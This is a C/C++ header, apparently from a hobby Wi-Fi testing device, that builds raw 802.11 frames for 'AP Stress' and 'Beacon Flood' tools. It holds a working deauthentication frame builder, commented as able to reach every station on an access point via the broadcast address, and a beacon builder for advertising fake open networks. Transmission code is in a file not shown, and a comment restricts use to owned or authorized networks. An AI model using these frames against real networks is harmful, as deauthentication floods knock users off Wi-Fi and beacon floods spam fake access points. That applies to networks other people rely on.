// Pure 802.11 frame builders for the transmit-based test tools (AP Stress, Beacon Flood). No Arduino
// or radio dependency, so the exact byte layout is unit-tested on a PC (see tests/). The radio-facing
// code that actually transmits these frames lives in wifiattack.cpp.
//
// WARNING: these frames are transmitted. The tools built on them are for a network you own or are
// explicitly authorized to test.
#pragma once
#include <stdint.h>
#include <stddef.h>
#include <string.h>

static const size_t FB_DEAUTH_LEN = 26;    // a deauth frame is always this long
static const size_t FB_BEACON_MAX = 128;   // an upper bound on a beacon this builder makes

// Deauthentication frame telling `client` it has been disconnected from `ap`. `client` is usually the
// broadcast address FF:FF:FF:FF:FF:FF, which reaches every station associated with the AP at once.
// Writes FB_DEAUTH_LEN bytes into `f` and returns that length.
static inline size_t buildDeauth(uint8_t *f, const uint8_t ap[6], const uint8_t client[6], uint16_t reason)
{
    f[0] = 0xC0; f[1] = 0x00;                 // frame control: management, deauth (subtype 12)
    f[2] = 0x00; f[3] = 0x00;                 // duration
    memcpy(f + 4,  client, 6);                // addr1: receiver
    memcpy(f + 10, ap, 6);                    // addr2: transmitter (the AP's address)
    memcpy(f + 16, ap, 6);                    // addr3: BSSID
    f[22] = 0x00; f[23] = 0x00;               // sequence control (the driver fills this in)
    f[24] = (uint8_t)(reason & 0xFF);
    f[25] = (uint8_t)((reason >> 8) & 0xFF);  // reason code, little-endian
    return FB_DEAUTH_LEN;
}

// Beacon frame advertising an open network `ssid` on `channel` from `bssid`. Writes the frame into `f`
// (at most FB_BEACON_MAX bytes) and returns its length. This is the minimum a scanner needs to list
// the SSID as a nearby access point.
static inline size_t buildBeacon(uint8_t *f, const char *ssid, const uint8_t bssid[6], uint8_t channel)
{
    size_t n = 0;
    f[n++] = 0x80; f[n++] = 0x00;             // frame control: management, beacon (subtype 8)
    f[n++] = 0x00; f[n++] = 0x00;             // duration
    for (int i = 0; i < 6; i++) f[n++] = 0xFF;    // addr1: broadcast
    memcpy(f + n, bssid, 6); n += 6;          // addr2: transmitter
    memcpy(f + n, bssid, 6); n += 6;          // addr3: BSSID
    f[n++] = 0x00; f[n++] = 0x00;             // sequence control

    for (int i = 0; i < 8; i++) f[n++] = 0x00;    // timestamp
    f[n++] = 0x64; f[n++] = 0x00;             // beacon interval: 100 TU
    f[n++] = 0x01; f[n++] = 0x04;             // capability info: ESS (open)

    size_t slen = strnlen(ssid, 32);          // SSID element
    f[n++] = 0x00; f[n++] = (uint8_t)slen;
    memcpy(f + n, ssid, slen); n += slen;

    static const uint8_t RATES[] = {0x82, 0x84, 0x8B, 0x96, 0x0C, 0x12, 0x18, 0x24};
    f[n++] = 0x01; f[n++] = (uint8_t)sizeof(RATES);   // supported rates element
    memcpy(f + n, RATES, sizeof(RATES)); n += sizeof(RATES);

    f[n++] = 0x03; f[n++] = 0x01; f[n++] = channel;   // DS parameter set: current channel
    return n;
}
